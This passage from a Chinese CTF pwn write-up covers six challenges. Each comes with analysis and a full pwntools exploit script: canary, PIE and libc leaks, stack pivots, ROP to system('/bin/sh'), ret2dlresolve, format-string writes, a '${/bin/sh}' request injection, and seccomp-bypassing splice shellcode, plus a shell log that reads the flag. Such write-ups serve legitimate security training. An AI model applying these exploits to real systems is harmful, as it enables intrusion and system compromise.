由于libc每次运行时，其低位的值不会改变，所以最后一个值默认为0x8b，那我们就可以直接发送一个换行符，然后将接收到的%s打印出来的buf地址内的内容加个前缀0x8b，就可以获得libc_start_main+139的地址了

![Snipaste_2026-10-21_15-38-35.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-21_15-38-35.png>)

然后再根据我们从libc.so.6中获得的这个部分的地址从而得到libc基址

由于这里我们是重新执行了play函数。所以我们需要栈迁移，从而达到getshell的目的

## 栈迁移分析

这里只能覆盖rip，所以常规的跳转到bss段的这些方法都不行，因为无法向bss写入rop，但是考虑到我们这里的buf以及buf的地址我们都知道且buf能写，所以我们直接向buf中写入rop，然后用leave;ret;跳转到这个buf其实的位置，就能成功完成栈迁移

## getshell

这里没有pop rdi，但是可以从libc.so.6中获取

![Snipaste_2026-10-21_15-43-36.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-21_15-43-36.png>)





---

## exp

```python
from pwn import *

context.log_level='debug'
context.arch = 'amd64'
context.os = 'linux'

# p = process('./pwn')
e = ELF('./pwn')

p = remote('nc1.ctfplus.cn', 36523)

p.recvuntil(b'buf address: ')
buf_addr=int(p.recvuntil(b'\n',drop=True),16)
log.success(f'buf_addr -> {hex(buf_addr)}')
payload=cyclic(0x28)
p.sendline(payload)
p.recvuntil(b'I give you so much printf,but how to use it')
print(p.recv(0x28))
leak=b'\x00'+p.recv(8)[1:]
canary=u64(leak)
log.success(f'canary -> {hex(canary)}')
rbp=u64(p.recv(6).ljust(8,b'\x00'))
log.success(f'rbp -> {hex(rbp)}')
libc = ELF('./libc.so.6')
libc_offset=rbp+0xb8-0x10
log.success(f'libc_offset -> {hex(libc_offset)}')

leave_ret=0x0000000000401213
bss=0x404d00
payload  = cyclic(0x28)
payload += p64(canary)
payload += p64(libc_offset + 0x30)   # saved rbp 改成 libc_leak + 0x30
payload += p64(0x4011AF)            # 回到 play 入口（或 play 的某处）
p.send(payload.ljust(0x40, b'\x00'))


# gdb.attach(p)
p.recvuntil(b'buf address: ')
buf_addr2 = int(p.recvuntil(b'\n', drop=True), 16)
log.info(f'buf_addr2 = {hex(buf_addr2)}')   # 应该 == libc_leak

p.send(b'\n')

p.recvuntil(b'I give you so much printf,but how to use it')
libc_val = u64((p8(0x8b)+p.recv(6)[1:]).ljust(8, b'\x00'))
log.success(f'libc_val -> {hex(libc_val)}')   # = __libc_start_main+139

libc_base = libc_val - libc.symbols['__libc_start_main'] - 139
log.success(f'libc_base -> {hex(libc_base)}')

libc.address=libc_base
rdi=0x000000000010c08d+libc_base
leave=0x0000000000401213
print(hex(rdi))
ret=0x000000000040101a
binsh=next(libc.search(b'/bin/sh\x00'))
system=libc.symbols['system']
payload=p64(ret)+p64(rdi)+p64(binsh)+p64(system)+cyclic(0x8)+p64(canary)+p64(libc_offset)+p64(leave_ret)
p.sendline(payload)

p.interactive()
```



---





# TreeDiagram

这道题给了源代码，分析起来就要好很多

通过阅读源代码，可以得知这个程序处理用户输入的流程：

先是读取请求，然后交给parse_request来解析，最后由dispatch_job执行

请求格式在题目开头就已经给出

## 分析程序

由main函数读取用户输入，然后调用classify_clock函数，

![Snipaste_2026-10-21_15-59-00.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-21_15-59-00.png>)

这个函数会对time分成三个状态，分别是，past，wait和near

在main函数中，只会拦截状态为near的，所以我们根据time(0)返回unix当前时间戳，就能卡代码先后顺序，成功让状态为past

![Snipaste_2026-10-21_16-00-39.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-21_16-00-39.png>)

接着会执行dispatch_job函数，

![image-20261021160158116.png](<../content/binary/question ctf 2026/img/image-20261021160158116.png>)

在这个函数中，runner用于执行用户定义的任务，可以发现，clock_past不会调用secommp

![Snipaste_2026-10-21_16-04-19.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-21_16-04-19.png>)

在limit中，可以发现，是没禁用execve的

![Snipaste_2026-10-21_16-05-39.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-21_16-05-39.png>)

紧接着会调用run_record函数

![Snipaste_2026-10-21_16-07-15.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-21_16-07-15.png>)

这里就能成功getshell

```shell
$ $ cd ..
[DEBUG] Sent 0x6 bytes:
    b'cd ..\n'
[DEBUG] Received 0x2 bytes:
    b'$ '
$ $ ls
[DEBUG] Sent 0x3 bytes:
    b'ls\n'
[DEBUG] Received 0x90 bytes:
    b'app  boot  etc\t home  lib32  libx32  mnt  proc  run   srv\t sys  usr\r\n'
    b'bin  dev   flag  lib   lib64  media   opt  root  sbin  start.sh  tmp  var\r\n'
app  boot  etc  home  lib32  libx32  mnt  proc  run   srv        sys  usr
bin  dev   flag  lib   lib64  media   opt  root  sbin  start.sh  tmp  var
[DEBUG] Received 0x2 bytes:
    b'$ '
$ $ cat flag
[DEBUG] Sent 0x9 bytes:
    b'cat flag\n'
[DEBUG] Received 0x2c bytes:
    b'QCTF{7bc1553f-5492-4175-ab02-300fd276a37f}\r\n'
QCTF{7bc1553f-5492-4175-ab02-300fd276a37f}
```



---

## exp

```python
from pwn import *

context.log_level = 'debug'
context.arch = 'amd64'
context.os = 'linux'

p = process('./vuln')
p = remote('nc1.ctfplus.cn', 32571)

p.recvuntil(b'> ')
p.sendline(b'1')

req  = b'time = 0\n'
req += b'id = ${/bin/sh}\n'
req += b'---\n'
req += b'EOF\n'
p.send(req)

p.interactive()
```



# deepsleep

先看一下安全机制

![Snipaste_2026-10-21_16-14-06.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-21_16-14-06.png>)

保护全开的，

![Snipaste_2026-10-21_16-14-47.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-21_16-14-47.png>)

根据IDA，有三个选项，在选项3这里可以泄露canary，而选项3可以泄露pie，

## 泄露pie

![Snipaste_2026-10-21_16-16-50.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-21_16-16-50.png>)

这里可以泄露出do_wakeup函数的地址，从而得到pie基址

## 泄露canary

![Snipaste_2026-10-21_16-33-52.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-21_16-33-52.png>)

这里一样的可以写到0x18的位置，然后再加上一个换行符就能成功泄露canary了，并且由于程序会自动恢复canary，所以不用担心覆盖了canary导致stack smashing detected的问题

## 栈溢出+后门 getshell

![Snipaste_2026-10-21_16-36-04.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-21_16-36-04.png>)

这里直接栈溢出，然后跳转到后门函数即可

![Snipaste_2026-10-21_16-36-34.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-21_16-36-34.png>)

这里需要注意的是，直接跳转到执行system部分即可

![Snipaste_2026-10-21_16-38-58.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-21_16-38-58.png>)

![Snipaste_2026-10-21_16-39-53.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-21_16-39-53.png>)



---

## exp

```python
from pwn import *

context.log_level = 'debug'
context.arch = 'amd64'
context.os = 'linux'

# p = process('./deepsleep')
p = remote('nc1.ctfplus.cn', 44192)

p.recvuntil(b'> ')
p.sendline(b'3')
p.recvuntil(b'[bot] my canary sleeps on that stamp zzz...')
p.sendline(cyclic(0x18))
print(p.recvuntil(cyclic(0x18)))
canary=u64(b'\x00'+p.recv(8).lstrip(b'\n'))
log.success('canary -> '+hex(canary))

p.recvuntil(b'> ')
p.sendline(b'1')
p.recvuntil(b'> ')
p.sendline(b'/ping')
p.recvuntil(b'[bot] result: my wake-up routine lives at ')
leak_pie=int(p.recvuntil(b'\n',drop=True),16)
pie=leak_pie-0x1719
log.success('pie -> '+hex(pie))

p.recvuntil(b'> ')
p.sendline(b'wakeup')
p.recvuntil(b'):')
payload=cyclic(0x28)+p64(canary)+p64(0)+p64(0x1A3A+pie)
p.sendline(payload)

p.interactive()
```



# CanNotRet

程序除了NX，其他保护机制一个都没开，先看反汇编，知晓程序的逻辑

## IDA分析

![Snipaste_2026-10-24_15-03-34.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-24_15-03-34.png>)

这里很明显有个后门函数

![Snipaste_2026-10-24_15-04-24.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-24_15-04-24.png>)

main函数这里会先执行cannotret函数再执行lose函数，这里的话作者很友善，给了我们rbp的值，但其实让我们自己用fmt泄露也是可以的，然后程序会检查retaddr和rbp是否被修改，被修改就直接退出程序，由于retaddr肯定是返回到main的特定地址，且程序没开PIE，所以每次的地址是固定的，直接用gdb调试就能得到retaddr

## gdb

![Snipaste_2026-10-24_15-07-10.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-24_15-07-10.png>)

可以看到，这里的retaddr为0x401390，然后隔两个位置就是很熟悉的lose函数的地址，推测这里是cannotret执行完后交由main初始化lose函数后执行lose函数的入口地址，buf的长度是0x20，可输入0x40，刚好能覆盖到这个位置。为验证，继续往下走，观察栈的变化

![Snipaste_2026-10-24_15-09-59.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-24_15-09-59.png>)

![Snipaste_2026-10-24_15-10-20.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-24_15-10-20.png>)

![Snipaste_2026-10-24_15-10-42.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-24_15-10-42.png>)

结合汇编代码以及调用链和寄存器信息，可以判定，覆盖此处位置就能执行任意地址，于是将其覆盖为backdoor即可

## exp

```python
from pwn import *

context.log_level = 'debug'
context.arch = 'amd64'
context.os = 'linux'

p = process('./pwna')
# p = remote('nc1.ctfplus.cn', 41522)

p.recvuntil(b'Oh I am so kind. This is a gift for you: ')
savedregs_rbp=int(p.recvuntil(b'.',drop=True),16)
log.success('savedregs(rbp) -> '+hex(savedregs_rbp))

payload=cyclic(0x20)+p64(savedregs_rbp)+p64(0x401390)+p64(0)+p64(0x04011F4)
p.send(payload)

p.interactive()
```



---



# 旮旯给木

## 程序基础信息

- 根据checksec显示，程序是Partial RELRO，没canary，没pie

## IDA分析

> [!TIP]
>
> 通过运行，可以知道程序的大概逻辑，根据大概逻辑去分析程序结构

![Snipaste_2026-10-25_10-45-14.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-25_10-45-14.png>)

![Snipaste_2026-10-25_10-45-40.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-25_10-45-40.png>)

![Snipaste_2026-10-25_10-46-07.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-25_10-46-07.png>)

![Snipaste_2026-10-25_10-46-25.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-25_10-46-25.png>)

> [!WARNING]
>
> 可以发现程序中有pop rdi;ret gadgets，然后又栈溢出点以及有足够的向bss段写入数据的语句，一开始是想着用\_\_libc_csu_init_来写的，但是结合提示，应该是有更简便的方法，就是ret2_dl_resolve了

## ret2_dl_resolve原理介绍

> [!TIP]
>
> 因为本人之前还没怎么用过这个攻击技术，所以专门上网去了解了一下，然后顺便拿这道题练练手

这个攻击技术的原理是，利用程序的**延迟绑定机制**，伪造动态链接器所需的查表结构，诱导_dl_runtime_resolve解析任意函数，但前提是程序有调用库函数

### 正常的延迟绑定：

程序第一次调用某个库函数时，GOT表里还没有真实地址。PLT会把一个重定位索引(reloc_index)压栈，然后跳进_dl_runtime_resolve。动态链接器拿着这个索引，依次查三张表：

1. .rela.plt：根据索引找到重定位项，得到符号表下标
2. .dynsym：根据下标找到符号表项，得到函数名再字符串表中的偏移
3. .dynstr：根据偏移拿到函数名字符串(如 “read”)，然后去libc里查出真实的地址，写回GOT并跳转

### 攻击者：

ret2dl_resolve不把reloc_index交给真实的重定位表，而是让它指向黑客在可写内存（通常是.bss）中伪造的整套结构

具体伪造链如下：

- 伪造重定位项：传入一个精心计算的reloc_index，让链接器算出的地址落在被黑客控制的区域。伪造的ELF64_Rela中，r_info的高位指向黑客伪造的符号表下标，低位必须通过类型检查(R_X86_64_JUMP_SLOT)
- 伪造符号表项：链接器顺着r_info找到伪造的ELF64_Sym，其中的st_name被设置成指向写入system的字符串
- 伪造字符串：在可写内存里写上"system\0"

### 触发前提：

需要在ROP链中把栈布置好，让程序执行到plt[0]（即_dl_runtime_resolve的入口），并把reloc_index设置成指向黑客伪造的假结构，通常需要先用read等函数把伪造数据写进 .bss，再发起第二次触发。

## exp

```python
from pwn import *

context.log_level = 'debug'
context.arch = 'amd64'
context.os = 'linux'

p = process('./pwna')
e=ELF('./pwna')
# p = remote('nc1.ctfplus.cn', 49238)

# gdb.attach(p)
PLT0 = e.get_section_by_name('.plt').header.sh_addr # 获取plt段的第0项的地址(也就是_dl_runtime_resolve的起始地址)
rdi=0x000000000040121a
ret=0x000000000040101a
save_name_bss=0x40F384   # 存储伪造结构的bss地址
dlresolve = Ret2dlresolvePayload(
    e, symbol="system", # 传参传入文件解析对象，要解析的函数名，以及函数的参数，和保存的位置
    args=["/bin/sh"], # 写入binsh字符串，方便后续弹参
    data_addr=save_name_bss
    )
# gdb.attach(p)
p.recvuntil('请选择：'.encode())
p.sendline(b'1')
p.recvuntil('请选择：'.encode())
p.sendline(b'0')
p.recvuntil('请输入存档名称（0x0 ~ 0x100 字节）：'.encode())
p.sendline(dlresolve.payload)

p.recvuntil('请选择：'.encode())
p.sendline(b'9')
p.recvuntil('请选择：'.encode())
p.sendline(b'2')
# gdb.attach(p)
p.recvuntil('请输入要加载的存档名称，回到你留下的那个春天：'.encode())
payload=cyclic(0x40)+p64(0)+p64(rdi)+p64(save_name_bss+dlresolve.payload.find(b"/bin/sh"))
# 撰写溢出payload，弹参binsh到rdi上，供以system调用，find可以找到这个字符串的偏移
payload+=p64(PLT0)+p64(dlresolve.reloc_index)
# 调用_dl_runtime_resolve，reloc_index由_dl_runtime_resolve自己push进栈
p.sendline(payload)

p.interactive()
```

---



# Simdebug

## 一样的先看基本信息

![Snipaste_2026-10-31_08-36-21.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-31_08-36-21.png>)

## 接着看IDA

![Snipaste_2026-10-31_08-37-01.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-31_08-37-01.png>)

可以发现mode是一个bss段上的变量，同时我们经过运行可以发现一开始是先进入render_user函数的，

![Snipaste_2026-10-31_08-37-53.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-31_08-37-53.png>)

这个函数有snprintf，存在fmt，我们可以先泄露栈上地址，结合题目安全保护机制，可以算出pie基址，顺带可以计算出libc基址。然后主函数是一共可以执行三次的，所以第二次我们就可以利用fmt修改mode的值进而进入admin函数

![Snipaste_2026-10-31_08-39-24.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-31_08-39-24.png>)

可以发现这个admin函数存在缓冲区溢出，刚好能覆盖rbp和rip，发现还有一个debug函数，这里刚好有足够的空间给我们进行栈溢出

![Snipaste_2026-10-31_08-42-28.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-31_08-42-28.png>)

接着我们跳转到这个函数上执行栈溢出同时利用题目给的libc就能成功提权了

> [!CAUTION]
>
> 这里有个地方得很注意，注释部分是我一开始写的exp，再debug函数进行栈溢出时，可以发现我输入的字符其小端序高位还有一个不知哪里来的\x00，也就是0x4141414141414100，这就导致我们的栈被破坏了，一开始我想的是就少发一个字母，这样就能不造成后续ROP的错位，但是发现在debug状态下一步步执行下去是能成功getshell的，但是不要debug不管是本地还是远程都不行了，后来看read中的fgets应该是存在一个缓冲区的时序问题的，debug刚好能有足够的时间来避免这个问题，但无gdb的代码执行速度很快，就会被时序问题进行影响，唯一的办法就是少发一个字节，这样缓冲区上就没有多余的字符影响我们debug函数中的写入了

## exp

```python
from pwn import *

context.log_level = 'debug'
context.arch = 'amd64'
context.os = 'linux'

# p = process('./test')
e = ELF('./test')
libc=ELF('./libc.so.6')

p=remote('nc1.ctfplus.cn',44007)

# gdb.attach(p)
p.recvuntil(b'template:')
p.send(b'%81$p.%93$p.%68$p......\n')
p.recvuntil(b'preview:\n')
pie=int(p.recvuntil(b'.',drop=True),16)-0x1453
libc_base=int(p.recvuntil(b'.',drop=True),16)-libc.symbols['__libc_start_main']-128
log.success(f'PIE -> {hex(pie)}  libc_base -> {hex(libc_base)}')
rbp=int(p.recvuntil(b'.',drop=True),16)
log.success(f'rbp -> {hex(rbp)}')

mode_addr=0x7060+pie
p.recvuntil(b'template:')
payload=fmtstr_payload(4, {mode_addr:1})+b'.......'
print(len(payload))
assert len(payload) <= 32
p.sendline(payload)

p.recvuntil(b'template:')
debug_fun = 0x01290 + pie
payload = b'B' * 0x88 + p64(debug_fun)[:7]   # 143 字节，fgets 读满，管道空
p.send(payload)

p.recvuntil(b'[debug] patch current frame:\n')
binsh = libc_base + next(libc.search(b'/bin/sh\x00'))
system = libc_base + libc.symbols['system']
rdi = libc_base + 0x2a3e5

payload2  = b'A' * 0x40
payload2 += p64(0)
payload2 += p64(rdi)
payload2 += p64(binsh)
payload2 += p64(system)
p.sendline(payload2)

# gdb.attach(p)
# p.recvuntil(b'template:')
# debug_fun=0x01290+pie
# payload=b'B'*0x88+p64(debug_fun)
# p.send(payload)

# sleep(5)
# p.recvuntil(b'[debug] patch current frame:\n')
# binsh=libc_base+next(libc.search(b'/bin/sh\x00'))
# system=libc_base+libc.symbols['system']
# rdi=libc_base+0x000000000002a3e5
# ret=0x000000000000101a+pie
# payload=b'A' * (0x40-0x1)+p64(rbp)+p64(rdi)+p64(binsh)+p64(system)
# p.sendline(payload)

# payload=b'/bin/sh\x00'+b'\x00'*8+b'A' * (0x40-0x1-0x10)+p64(rbp-0x500)+p64(rdi)+p64(rbp-0x57)+p64(system)
# p.sendline(payload)

p.interactive()
```



---



# 纸迹

## 先看基本信息

![Snipaste_2026-10-31_08-49-12.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-31_08-49-12.png>)

可以发现很奇妙啊，居然其他全开了但就是没开NX，那题目的突破点大概率在这里了

## 看IDA

![Snipaste_2026-10-31_08-52-35.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-31_08-52-35.png>)

这个s变量是程序的主存储目标，先看第一个函数，

![Snipaste_2026-10-31_08-53-33.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-31_08-53-33.png>)

可以发现会先输入一个route再输入label，这里就会向s数组的+20位移处写入label

![Snipaste_2026-10-31_08-54-41.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-31_08-54-41.png>)

再看下一个函数preview，这里会打印label，并且由于snprintf的存在，会写入格式化字符串，所以当我们输入的是%p类似的fmt攻击语句，就能泄露栈上的地址

![Snipaste_2026-10-31_08-57-14.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-31_08-57-14.png>)

这里成功泄露出了pie基址，canary，rbp地址，由于不知道s[0]后续有没有用，所以干脆一并获取处理了。这样程序的几个大阻碍就被扫平了

![Snipaste_2026-10-31_08-58-38.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-31_08-58-38.png>)

接下来的payload函数会读取最大为0x400的数据，可惜不能栈溢出，因为是存储在0x4060程序偏移处的变量的

![Snipaste_2026-10-31_08-59-30.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-31_08-59-30.png>)

但是！我们可以发现这个函数会把刚刚我们输入的payload原封不动地赋给v6数组！而且还是传入的指针，这就意味着可以栈溢出！结合栈的权限为rwxp，所以我们可以构造shellcode然后发到栈上最后跳转到栈上执行，这里就需要v6的地址，结合上面我们泄露的rbp以及调试可以计算出v6的地址

但是这道题是有seccomp的，我们先看一下具体阻止了哪些syscall

![Snipaste_2026-10-31_09-02-19.png](<../content/binary/question ctf 2026/img/Snipaste_2026-10-31_09-02-19.png>)

利用seccomp-tools，可以发现execve这些的都是被阻止的，并且实际调试发现open，read，write也是被禁的，所以ORW也用不了，并且其替代品也基本被禁完了(但是openat是可以用的)，但是结合题目提示，管道，我们可以编写shellcode来创建管道

1. `pipe()` 创建管道
2. `openat(AT_FDCWD, "flag", O_RDONLY)` 打开 flag 文件
3. `splice(file_fd → pipe_write, 0x100)` 把文件内容拼接到管道
4. `splice(pipe_read → stdout, n)` 把管道内容输出到标准输出

但是 `mov r8, 0x100` 这里本来应该是传入到寄存器r11的，但是实际调试发现其实是r8寄存器控制len这个字段的，所以就修改了一下

## exp

```python
from pwn import *

context.log_level = 'debug'
context.arch = 'amd64'
context.os = 'linux'

# p = process('./test')
e = ELF('./test')
libc=ELF('/usr/lib/x86_64-linux-gnu/libc.so.6')

p=remote('nc1.ctfplus.cn',13276)

p.recvuntil(b'route [1-3]: ')
p.sendline(b'2')
p.recvuntil(b'label: ')
p.sendline(b'%32$p.%26$p.%40$p.%41$p')

# gdb.attach(p)
p.recvuntil(b'[preview #')
leak_one_s_first=int(b'0x'+p.recvuntil(b']',drop=True),16)
p.recvuntil(b'label=')

pie=int(p.recvuntil(b'.',drop=True),16)-0x184B
libc_base=p.recvuntil(b'.',drop=True)
canary=int(p.recvuntil(b'.',drop=True),16)
rbp=int(p.recvuntil(b'\n',drop=True),16)
log.success(f's_first -> {hex(leak_one_s_first)}')
log.success(f'pie->{hex(pie)}\ncanary->{hex(canary)}')
log.success(f'rbp->{hex(rbp)}')

# gdb.attach(p)

v6_addr=rbp-0x9C
log.success(f'v6_addr -> {hex(v6_addr)}')

length = 0x180

# sc = asm(shellcraft.open('flag') + shellcraft.read('rax','rsp',0x100) + shellcraft.write(1,'rsp',0x100))
# sc = asm(shellcraft.openat(-100, 'flag', 0) +   # AT_FDCWD = -100
#          shellcraft.read('rax', 'rsp', 0x100) +
#          shellcraft.write(1, 'rsp', 0x100))

BSS=pie+0x4000+0x500
sc = asm("""
    sub rsp, 0x100
    mov rdi, rsp
    mov rax, 22
    syscall

    mov rax, 257
    mov rdi, -100
    lea rsi, [rip + path]
    xor rdx, rdx
    xor r10, r10
    syscall
    mov r8, rax

    mov rdi, r8
    xor rsi, rsi
    mov edx, [rsp + 4]
    xor r10, r10
    mov r8, 0x100
    xor r9, r9
    mov rax, 275
    syscall
    mov r12, rax

    mov edi, [rsp]
    xor rsi, rsi
    mov rdx, 1
    xor r10, r10
    mov r11, r12
    xor r9, r9
    mov rax, 275
    syscall

    mov rax, 60
    xor rdi, rdi
    syscall

    path: .asciz "flag"
""")
assert len(sc) < 148

log.success(f'break->{hex(pie+0x1c90)}')
buf = bytearray(b'\x90' * length)
buf[0:len(sc)] = sc
buf[148:156] = p64(canary)
buf[156:164] = p64(0)
buf[164:172] = p64(v6_addr)

p.recvuntil(b'payload length: ')
p.sendline(str(length).encode())
p.recvuntil(b'payload: ')
p.send(bytes(buf))

p.interactive()
```

